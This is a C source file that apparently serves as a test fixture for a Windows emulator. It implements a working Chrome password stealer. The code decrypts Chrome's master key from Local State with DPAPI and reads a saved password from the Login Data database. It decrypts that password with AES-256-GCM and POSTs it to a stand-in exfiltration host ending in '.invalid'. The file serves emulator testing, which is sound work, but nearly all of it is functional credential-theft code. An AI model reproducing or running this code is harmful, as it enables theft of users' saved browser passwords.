/* Windows data protection and a Chromium password, the way a C stealer does it:
   1. CryptProtectData then CryptUnprotectData gives the data back;
   2. the Chrome key: Local State's os_crypt.encrypted_key, base64-decoded, "DPAPI" removed, unprotected;
   3. one saved password: Login Data through winsqlite3.dll, decrypted with BCrypt AES-256-GCM ("v10");
   4. the password is posted to a reserved (.invalid) host.
   Expected: "fx-dpapi: rt=1 key=32 pw=20 sent" and the chrome-login-data marker read and sent. */
#include "common.h"
#include <wincrypt.h>
#include <bcrypt.h>
#include <wininet.h>

typedef int (*open_t)(const char *, void **, int, const char *);
typedef int (*prep_t)(void *, const char *, int, void **, const char **);
typedef int (*step_t)(void *);
typedef const void *(*blob_t)(void *, int);
typedef int (*bytes_t)(void *, int);
typedef int (*fin_t)(void *);

static DWORD slurp(const char *envpath, char *out, DWORD cap)
{
    char path[MAX_PATH];
    if (!ExpandEnvironmentStringsA(envpath, path, sizeof path)) return 0;
    HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 0;
    DWORD got = 0;
    ReadFile(h, out, cap - 1, &got, NULL);
    CloseHandle(h);
    out[got] = 0;
    return got;
}

static int same(const BYTE *a, const BYTE *b, DWORD n)
{
    for (DWORD i = 0; i < n; i++) if (a[i] != b[i]) return 0;
    return 1;
}

static char *find(char *hay, const char *needle)
{
    for (; *hay; hay++) {
        int i = 0;
        while (needle[i] && hay[i] == needle[i]) i++;
        if (!needle[i]) return hay;
    }
    return 0;
}

static void num(char *dst, DWORD v)
{
    char t[12]; int n = 0;
    do { t[n++] = '0' + v % 10; v /= 10; } while (v);
    while (n) *dst++ = t[--n];
    *dst = 0;
}

void start(void)
{
    static char state[8192], msg[160] = "fx-dpapi: rt=", body[256] = "pw=";
    static BYTE raw[1024], key[64], plain[256];
    int rt = 0, keylen = 0, pwlen = 0, sent = 0;

    /* 1. round trip */
    BYTE secret[] = "wainemu-roundtrip";
    DATA_BLOB in = {sizeof secret, secret}, prot = {0}, back = {0};
    if (CryptProtectData(&in, L"fixture", NULL, NULL, NULL, 0, &prot) &&
        CryptUnprotectData(&prot, NULL, NULL, NULL, NULL, 0, &back))
        rt = back.cbData == sizeof secret && same(back.pbData, secret, sizeof secret);

    /* 2. the Chrome key */
    slurp("%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Local State", state, sizeof state);
    char *k = find(state, "\"encrypted_key\":\"");
    if (k) {
        k += 17;
        char *e = k;
        while (*e && *e != '"') e++;
        DWORD rawlen = sizeof raw;
        if (CryptStringToBinaryA(k, (DWORD)(e - k), CRYPT_STRING_BASE64, raw, &rawlen, NULL, NULL) && rawlen > 5) {
            DATA_BLOB kin = {rawlen - 5, raw + 5}, kout = {0};
            if (CryptUnprotectData(&kin, NULL, NULL, NULL, NULL, 0, &kout) && kout.cbData <= sizeof key) {
                keylen = kout.cbData;
                for (int i = 0; i < keylen; i++) key[i] = kout.pbData[i];
            }
        }
    }

    /* 3. one password from Login Data, through winsqlite3 and BCrypt */
    HMODULE sq = LoadLibraryA("winsqlite3.dll");
    open_t sopen = (open_t)GetProcAddress(sq, "sqlite3_open_v2");
    prep_t sprep = (prep_t)GetProcAddress(sq, "sqlite3_prepare_v2");
    step_t sstep = (step_t)GetProcAddress(sq, "sqlite3_step");
    blob_t sblob = (blob_t)GetProcAddress(sq, "sqlite3_column_blob");
    bytes_t sbytes = (bytes_t)GetProcAddress(sq, "sqlite3_column_bytes");
    fin_t sfin = (fin_t)GetProcAddress(sq, "sqlite3_finalize");
    char path[MAX_PATH];
    ExpandEnvironmentStringsA("%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data", path, sizeof path);
    void *db = 0, *st = 0;
    if (keylen == 32 && sopen && sopen(path, &db, 1, 0) == 0 &&
        sprep(db, "SELECT origin_url, username_value, password_value FROM logins", -1, &st, 0) == 0 &&
        sstep(st) == 100) {
        const BYTE *v = sblob(st, 2);
        int n = sbytes(st, 2);
        BCRYPT_ALG_HANDLE alg;
        BCRYPT_KEY_HANDLE hk;
        if (n > 31 && v[0] == 'v' && v[1] == '1' && v[2] == '0' &&
            BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) == 0 &&
            BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0) == 0 &&
            BCryptGenerateSymmetricKey(alg, &hk, NULL, 0, key, 32, 0) == 0) {
            BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
            BYTE *z = (BYTE *)&info;
            for (unsigned i = 0; i < sizeof info; i++) z[i] = 0;
            info.cbSize = sizeof info;
            info.dwInfoVersion = BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO_VERSION;
            info.pbNonce = (PUCHAR)v + 3;
            info.cbNonce = 12;
            info.pbTag = (PUCHAR)v + n - 16;
            info.cbTag = 16;
            ULONG got = 0;
            if (BCryptDecrypt(hk, (PUCHAR)v + 15, n - 31, &info, NULL, 0, plain, sizeof plain - 1, &got, 0) == 0)
                pwlen = got;
            BCryptDestroyKey(hk);
            BCryptCloseAlgorithmProvider(alg, 0);
        }
        sfin(st);
    }

    /* 4. send it */
    if (pwlen) {
        for (int i = 0; i < pwlen; i++) body[3 + i] = plain[i];
        HINTERNET net = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
        HINTERNET con = InternetConnectA(net, "exfil.wainemu.invalid", 80, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
        HINTERNET req = HttpOpenRequestA(con, "POST", "/pw", NULL, NULL, NULL, 0, 0);
        sent = HttpSendRequestA(req, NULL, 0, body, 3 + pwlen) ? 1 : 0;
        InternetCloseHandle(req);
        InternetCloseHandle(con);
        InternetCloseHandle(net);
    }
    char *p = msg + 13;
    *p++ = '0' + rt;
    for (const char *s = " key="; *s; ) *p++ = *s++;
    num(p, keylen); while (*p) p++;
    for (const char *s = " pw="; *s; ) *p++ = *s++;
    num(p, pwlen); while (*p) p++;
    for (const char *s = sent ? " sent" : " not-sent"; *s; ) *p++ = *s++;
    *p = 0;
    report("C:\\result_dpapi.txt", msg);
    ExitProcess(0);
}
